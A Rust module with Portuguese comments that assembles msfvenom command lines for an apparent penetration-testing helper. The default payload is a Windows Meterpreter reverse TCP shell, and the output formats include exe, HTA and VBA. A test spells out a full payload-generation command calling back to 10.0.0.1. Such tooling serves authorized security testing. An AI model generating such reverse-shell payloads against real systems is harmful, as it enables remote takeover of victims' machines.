//! Montagem do comando `msfvenom` (lógica pura, testada).
//!
//! A dor do msfvenom é lembrar as flags e compor a linha. Aqui guardamos os
//! campos comuns e geramos tanto o argv (pra rodar sem shell, sem problema de
//! aspas) quanto a linha pronta pra copiar e colar.

/// Formatos de saída mais usados; FORMAT cicla entre eles com ←/→.
pub const FORMATS: &[&str] = &[
    "exe", "elf", "raw", "python", "psh", "dll", "macho", "war", "hta-psh", "vba", "bash",
];

/// Um campo do formulário. `choices` vazio = texto livre; senão, cicla entre eles.
#[derive(Clone, Debug)]
pub struct VField {
    pub name: &'static str,
    pub value: String,
    pub choices: &'static [&'static str],
}

#[derive(Clone, Debug)]
pub struct Venom {
    pub fields: Vec<VField>,
}

impl Default for Venom {
    fn default() -> Self {
        let f = |name, value: &str, choices| VField {
            name,
            value: value.into(),
            choices,
        };
        Venom {
            fields: vec![
                f("PAYLOAD", "windows/x64/meterpreter/reverse_tcp", &[]),
                f("LHOST", "", &[]),
                f("LPORT", "4444", &[]),
                f("FORMAT", "exe", FORMATS),
                f("ENCODER", "", &[]),
                f("SAÍDA", "", &[]),
            ],
        }
    }
}

impl Venom {
    fn get(&self, name: &str) -> &str {
        self.fields
            .iter()
            .find(|f| f.name == name)
            .map(|f| f.value.trim())
            .unwrap_or("")
    }

    /// argv pro `Command::new("msfvenom")`: sem shell, sem aspas pra errar.
    pub fn args(&self) -> Vec<String> {
        let mut a: Vec<String> = Vec::new();
        a.push("-p".into());
        a.push(self.get("PAYLOAD").into());
        for key in ["LHOST", "LPORT"] {
            let v = self.get(key);
            if !v.is_empty() {
                a.push(format!("{key}={v}"));
            }
        }
        a.push("-f".into());
        a.push(self.get("FORMAT").into());
        let enc = self.get("ENCODER");
        if !enc.is_empty() {
            a.push("-e".into());
            a.push(enc.into());
        }
        let out = self.get("SAÍDA");
        if !out.is_empty() {
            a.push("-o".into());
            a.push(out.into());
        }
        a
    }

    /// Linha pronta pra copiar, com aspas onde precisa.
    pub fn command_line(&self) -> String {
        let mut s = String::from("msfvenom");
        for arg in self.args() {
            s.push(' ');
            s.push_str(&shell_quote(&arg));
        }
        s
    }

    /// Falta o essencial? Devolve o nome do campo vazio obrigatório.
    pub fn missing(&self) -> Option<&'static str> {
        if self.get("PAYLOAD").is_empty() {
            return Some("PAYLOAD");
        }
        // LHOST só é exigido por payloads reverse (o nome contém "reverse").
        if self.get("PAYLOAD").contains("reverse") && self.get("LHOST").is_empty() {
            return Some("LHOST");
        }
        None
    }
}

/// Envolve em aspas simples só quando há caractere fora do seguro.
fn shell_quote(s: &str) -> String {
    let safe = !s.is_empty()
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || "._/=:,-".contains(c));
    if safe {
        s.to_string()
    } else {
        format!("'{}'", s.replace('\'', "'\\''"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_a_reverse_payload_line() {
        let mut v = Venom::default();
        v.fields[1].value = "10.0.0.1".into(); // LHOST
        let line = v.command_line();
        assert_eq!(
            line,
            "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe"
        );
    }

    #[test]
    fn omits_empty_optionals_and_flags_missing_lhost() {
        let v = Venom::default(); // LHOST vazio, payload reverse
        assert_eq!(v.missing(), Some("LHOST"));
        let args = v.args();
        assert!(!args.iter().any(|a| a == "-e" || a == "-o"));
        assert!(!args.iter().any(|a| a.starts_with("LHOST=")));
    }

    #[test]
    fn quotes_only_when_needed_and_adds_output() {
        let mut v = Venom::default();
        v.fields[1].value = "10.0.0.1".into();
        v.fields[5].value = "/tmp/a b.exe".into(); // SAÍDA com espaço
        let line = v.command_line();
        assert!(line.ends_with("-o '/tmp/a b.exe'"), "linha: {line}");
    }
}
